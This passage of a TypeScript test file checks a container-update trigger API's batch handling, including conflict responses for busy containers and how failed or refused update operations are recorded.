          updateOperationStore.updateOperation('started-operation', {
            status: 'in-progress',
            phase: 'prepare',
          });
          updateOperationStore.markOperationTerminal('finished-operation', { status: 'succeeded' });
          throw error;
        });

        await triggerApi.runTriggerBatch(req, res);

        expect(res.status).toHaveBeenCalledWith(ErrorType === UpdateRequestError ? 422 : 500);
        expect(updateOperationStore.getOperationById('waiting-operation')).toMatchObject({
          status: 'failed',
          phase: 'failed',
          lastError: 'Could not read https://[REDACTED]@compose.example.com/compose.yml',
        });
        expect(updateOperationStore.getActiveOperationByContainerId('waiting')).toBeUndefined();
        expect(updateOperationStore.getOperationById('started-operation')?.status).toBe(
          'in-progress',
        );
        expect(updateOperationStore.getOperationById('finished-operation')?.status).toBe(
          'succeeded',
        );
      },
    );

    test.each([
      ['queued', 'Container update already queued'],
      ['in-progress', 'Container update already in progress'],
    ] as const)(
      'reports a %s conflict after the eligible sibling settles',
      async (status, error) => {
        const blocking = addBlockingOperation(status);
        req.body = [
          { id: 'busy', operationId: 'refused-operation' },
          { id: 'free', operationId: 'free-operation' },
        ];
        const sibling = Promise.withResolvers<void>();
        triggerBatch.mockImplementation(async () => {
          await sibling.promise;
          updateOperationStore.markOperationTerminal('free-operation', { status: 'succeeded' });
        });

        const response = triggerApi.runTriggerBatch(req, res);
        try {
          expect(triggerBatch).toHaveBeenCalledExactlyOnceWith(
            [container('free')],
            { operationIds: new Map([['free', 'free-operation']]) },
            true,
          );
          expect(res.status).not.toHaveBeenCalled();
        } finally {
          sibling.resolve();
          await response;
        }

        expect(res.status).toHaveBeenCalledWith(409);
        expect(res.json).toHaveBeenCalledWith(expect.objectContaining({ error }));
        expect(updateOperationStore.getOperationById('free-operation')?.status).toBe('succeeded');
        expect(updateOperationStore.getOperationById('refused-operation')).toMatchObject({
          containerId: 'busy',
          status: 'failed',
          phase: 'failed',
          lastError: error,
        });
        expect(updateOperationStore.getOperationById(blocking.id)).toMatchObject(blocking);
      },
    );

    test('skips the provider when every container is busy', async () => {
      const blocking = addBlockingOperation('queued');
      updateOperationStore.insertOperation({
        id: 'other-blocking-operation',
        containerId: 'other-busy',
        containerName: 'other-busy',
        status: 'in-progress',
      });
      req.body = [{ id: 'busy' }, { id: 'other-busy', operationId: 'refused-operation' }];

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Container update already queued' }),
      );
      expect(triggerBatch).not.toHaveBeenCalled();
      expect(updateOperationStore.getOperationsByContainerId('busy')).toHaveLength(1);
      expect(updateOperationStore.getOperationById(blocking.id)).toMatchObject(blocking);
      expect(updateOperationStore.getOperationById('refused-operation')).toMatchObject({
        status: 'failed',
        lastError: 'Container update already in progress',
      });
    });

    test('reports the conflict and closes an eligible reservation when batch setup fails', async () => {
      addBlockingOperation('in-progress');
      req.body = [{ id: 'busy' }, { id: 'free', operationId: 'free-operation' }];
      triggerBatch.mockRejectedValue(new Error('Could not read Compose file'));

      await triggerApi.runTriggerBatch(req, res);

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith(
        expect.objectContaining({ error: 'Container update already in progress' }),
      );
      expect(updateOperationStore.getOperationById('free-operation')).toMatchObject({
        status: 'failed',
        lastError: 'Could not read Compose file',
      });
    });
  });
});
